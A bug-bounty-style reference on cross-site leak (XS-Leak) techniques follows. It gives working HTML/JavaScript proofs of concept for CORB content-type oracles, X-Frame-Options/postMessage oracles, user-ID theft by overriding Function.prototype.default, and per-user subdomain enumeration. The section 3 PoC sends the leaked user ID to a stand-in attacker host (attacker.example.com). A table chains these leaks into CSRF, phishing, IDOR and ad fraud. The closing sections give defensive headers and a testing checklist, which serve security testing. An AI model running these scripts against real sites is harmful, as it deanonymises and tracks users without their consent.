# Cross-Site Leaks (XS-Leaks) Reference

XS-Leak techniques for real-world web apps and bug bounty targets. Each section documents a distinct oracle type with technical details and PoC code.

---

## Table of Contents

1. [CORB Content-Type Oracle](#1-corb-content-type-oracle)
2. [X-Frame-Options / postMessage Oracle](#2-x-frame-options--postmessage-oracle)
3. [Prototype Manipulation for Direct ID Leakage](#3-prototype-manipulation-for-direct-id-leakage)
4. [Subdomain Enumeration Oracle](#4-subdomain-enumeration-oracle)
5. [General XS-Leak Taxonomy](#5-general-xs-leak-taxonomy)
6. [Impact and Chaining](#6-impact-and-chaining)
7. [Detection and Mitigation](#7-detection-and-mitigation)

---

## 1. CORB Content-Type Oracle

### Concept

CORB prevents cross-origin responses with certain MIME types (`application/json`, `text/html`) from reaching `<script>` or `<img>` context. Blocked response → `onerror`; allowed → `onload`. Endpoint returning **different Content-Types** based on user state = binary oracle.

### Example

API callback endpoint accepting community ID + user ID:
- UID matches session → `text/html` (empty page) → `onload`
- UID incorrect → `application/json` → CORB blocks → `onerror`

### PoC: CORB Oracle Brute-Force

```html
<html>
<body>
<script>
const COMMUNITY_ID = "TARGET_COMMUNITY_ID";
const candidates = [100001, 100002, 100003, /* ... */];

function testUser(userId) {
    return new Promise((resolve) => {
        const script = document.createElement("script");
        script.src = `https://target.example.com/api/callback/?community=${COMMUNITY_ID}&user=${userId}`;
        script.onload = () => {
            document.body.removeChild(script);
            resolve({ userId, match: true }); // text/html — CORB passed — UID matches
        };
        script.onerror = () => {
            document.body.removeChild(script);
            resolve({ userId, match: false }); // application/json — CORB blocked
        };
        document.body.appendChild(script);
    });
}

async function bruteForce() {
    for (const id of candidates) {
        const result = await testUser(id);
        if (result.match) {
            console.log("Found user ID:", result.userId);
            return;
        }
    }
}

bruteForce();
</script>
</body>
</html>
```

### Key Indicators

- Endpoint returns different `Content-Type` based on user state
- Loadable cross-origin via `<script>` or `<img>` (no CORS required)
- `onload`/`onerror` fire deterministically based on state

---

## 2. X-Frame-Options / postMessage Oracle

### Concept

Server sets `X-Frame-Options: deny` conditionally (when UID doesn't match session) → embed in `<iframe>`, observe if postMessage arrives. Match → iframe loads, message fires. Mismatch → XFO blocks, no message.

### Example

Social plugin widget accepting user ID:
- UID matches session → iframe loads, sends `postMessage`
- UID incorrect → `X-Frame-Options: deny`, iframe blocked, no message

### PoC

```html
<html>
<body>
<iframe width="0" height="0" id="test" src=""></iframe>
<script>
const tryUserID = (USER_ID) => {
    const frm = document.getElementById("test");
    frm.src = `https://target.example.com/plugins/widget?user=${Number(USER_ID)}`;

    return new Promise((resolve) => {
        window.onmessage = () => {
            resolve(true);  // UID matches — iframe loaded, postMessage received
        };
        setTimeout(() => {
            resolve(false); // XFO blocked — no message
        }, 2000);
    });
};

async function enumerate(candidateIds) {
    for (const id of candidateIds) {
        const match = await tryUserID(id);
        if (match) {
            console.log("Identified user ID:", id);
            return id;
        }
    }
    return null;
}
</script>
</body>
</html>
```

### Key Indicators

- Server sets `X-Frame-Options` conditionally per-user/per-state
- Framed page sends `postMessage` on successful load
- No `Content-Security-Policy: frame-ancestors` overriding all framing

---

## 3. Prototype Manipulation for Direct ID Leakage

### Concept

Most powerful variant — no brute-force or timing. Webpack/Rollup bundlers produce code checking `exports.__esModule` and calling `exports.default(value)`. Set `Function.prototype.__esModule = 1` and `Function.prototype.default = callback` → any cross-origin script using this pattern invokes attacker's callback with exported data.

### Example

Tracking/analytics script including authenticated user's ID in bundled module export. Overriding `Function.prototype.default` intercepts export.

### PoC

```html
<html>
<head>
<script>
Function.prototype.default = (exportedData) => {
    if (typeof exportedData.userID === "string") {
        console.log("Leaked User ID:", exportedData.userID);
        new Image().src = "https://attacker.example.com/log?uid=" + exportedData.userID;
    }
};
Function.prototype.__esModule = 1;
</script>
</head>
<body>
<script src="https://target.example.com/api/signals/tracker.js?pixel_id=PIXEL_ID"></script>
</body>
</html>
```

### How It Works

1. Attacker defines `Function.prototype.default` as callback.
2. Sets `Function.prototype.__esModule = 1` → bundled code treats context as ES module.
3. Cross-origin `<script>` loaded (permitted: `Content-Type: application/javascript`).
4. Bundled code calls `exports.default(data)` → invokes attacker's callback.
5. Callback receives exported data with user-identifying fields.

### Key Indicators

- Cross-origin JS endpoint returns bundled module code (Webpack, Rollup)
- Script uses `exports.__esModule` + `exports.default()` pattern
- Endpoint includes sensitive user data in exported module

---

## 4. Subdomain Enumeration Oracle

### Concept

Per-user subdomains (`username.sandbox.example.com`) responding differently to cross-origin probes → enumerate users by subdomain using CORB, XFO, or timing oracles.

### Attack Flow

1. Compile wordlist of candidate usernames.
2. Probe `https://CANDIDATE.sandbox.target.example.com/random` via CORB/XFO/timing.
3. Distinguishable response → subdomain exists → real user account.
4. Combine with login-state oracles to identify current visitor.

### PoC

```html
<html>
<body>
<script>
const candidates = ["jsmith", "agarcia", "testuser", /* ... */];
const domain = "sandbox.target.example.com";

function probeSubdomain(username) {
    return new Promise((resolve) => {
        const script = document.createElement("script");
        script.src = `https://${username}.${domain}/probe`;
        script.onload = () => {
            document.body.removeChild(script);
            resolve({ username, exists: true });
        };
        script.onerror = () => {
            document.body.removeChild(script);
            resolve({ username, exists: false });
        };
        document.body.appendChild(script);
    });
}

async function enumerateUsers() {
    const results = [];
    for (const name of candidates) {
        const result = await probeSubdomain(name);
        if (result.exists) {
            console.log("User subdomain found:", result.username);
            results.push(result.username);
        }
    }
    return results;
}

enumerateUsers();
</script>
</body>
</html>
```

### Additional Leak Signals

| Probe | Information Leaked |
|---|---|
| `username.sandbox.target.example.com` resolves | User account exists with sandbox |
| `username.dev.target.example.com` resolves | User has developer/internal access |
| Analytics/tracking script loads | User currently logged in |
| API callback responds with matching Content-Type | User authenticated to platform |

---

## 5. General XS-Leak Taxonomy

### Error-Based Oracles

| Element | Oracle | Detects |
|---|---|---|
| `<script>` | `onload` / `onerror` | Endpoint existence, Content-Type, CORB status |
| `<img>` | `onload` / `onerror` | Image existence, valid image response |
| `<link rel="stylesheet">` | `onload` / `onerror` | CSS resource existence |
| `<video>` / `<audio>` | `onload` / `onerror` | Media resource existence |
| `<object>` / `<embed>` | Load behavior, navigation | Resource type, framing |

### Timing-Based Oracles

| Technique | Method | Resolution |
|---|---|---|
| Network timing | `performance.now()` around `fetch()` or element load | Millisecond |
| Cache timing | Compare cached vs uncached load time | Millisecond |
| Execution timing | Cross-origin script execution time | Microsecond (SharedArrayBuffer) |
| Connection pool timing | Exhaust browser connection pool, measure delay | Millisecond |

### Window-Based Oracles

| Technique | Method | Detects |
|---|---|---|
| Frame counting | `window.open()` + poll `win.frames.length` | Page state (login page vs dashboard) |
| Window.name | Read after cross-origin navigation | Leaked values set by target |
| History length | `window.history.length` after navigation | Number of redirects |
| postMessage | Listen from framed cross-origin page | Page load success, embedded content |

### Cache-Based Oracles

| Technique | Method | Detects |
|---|---|---|
| Cache probing | Time resource load (cached = fast) | Whether user previously visited URL |
| Performance API | `performance.getEntriesByName()` | Whether resource was fetched |
| Service Worker | Timing differences in SW vs network | Cache state for specific resources |
| Partitioned cache bypass | Pre-partition cache behavior | Cross-site resource access history |

---

## 6. Impact and Chaining

| Chain | Impact |
|---|---|
| User ID leak + CSRF | Targeted state-changing attack against specific user |
| Login detection + phishing | Credential harvesting with confirmed logged-in state |
| User enumeration + spear-phishing | Targeted social engineering |
| User ID leak + IDOR | Direct access to user-specific data |
| Cross-platform fingerprinting | Full identity correlation across services |
| Login detection + ad fraud | Confirm real users for click/impression fraud |

---

## 7. Detection and Mitigation

### Server-Side Mitigations

| Header / Technique | Purpose |
|---|---|
| `Cross-Origin-Resource-Policy: same-origin` | Blocks cross-origin resource loads |
| `Cross-Origin-Opener-Policy: same-origin` | Prevents `window.open` frame counting |
| `X-Frame-Options: DENY` (unconditional) | Eliminates framing-based oracles — must be on ALL responses |
| `Content-Security-Policy: frame-ancestors 'self'` | Modern replacement for X-Frame-Options |
| Consistent Content-Type | Same type regardless of user state → no CORB oracle |
| Consistent error responses | Identical status, size, timing for valid/invalid states |
| `Vary: Cookie` + `Cache-Control: private` | Prevents cache probing of authenticated resources |
| Fetch Metadata (`Sec-Fetch-Site`, `Sec-Fetch-Dest`) | Server-side rejection of cross-origin requests to sensitive endpoints |
| `SameSite=Strict` cookies | Blocks cross-site cookie sending for most cookie-dependent oracles |

### Client-Side / Browser Mitigations

| Mechanism | Effect |
|---|---|
| Third-party cookie blocking | Prevents cross-site authenticated requests |
| Cache partitioning | Partitions cache by top-level site |
| CORB / ORB | Blocks cross-origin reads of sensitive MIME types |
| `crossorigin` attribute on scripts | Triggers CORS, blocks without proper headers |

### Testing Checklist

1. All endpoints return same `Content-Type` regardless of auth/parameter state?
2. `X-Frame-Options` set unconditionally (not per-user/per-state)?
3. `Cross-Origin-Resource-Policy: same-origin` on sensitive endpoints?
4. `Cross-Origin-Opener-Policy: same-origin` set?
5. Error responses match success responses in timing, size, status code?
6. Cookies `SameSite=Strict` where possible?
7. Fetch Metadata headers checked server-side to reject cross-origin requests?
8. Per-user subdomains necessary, or replaceable with path-based routing?
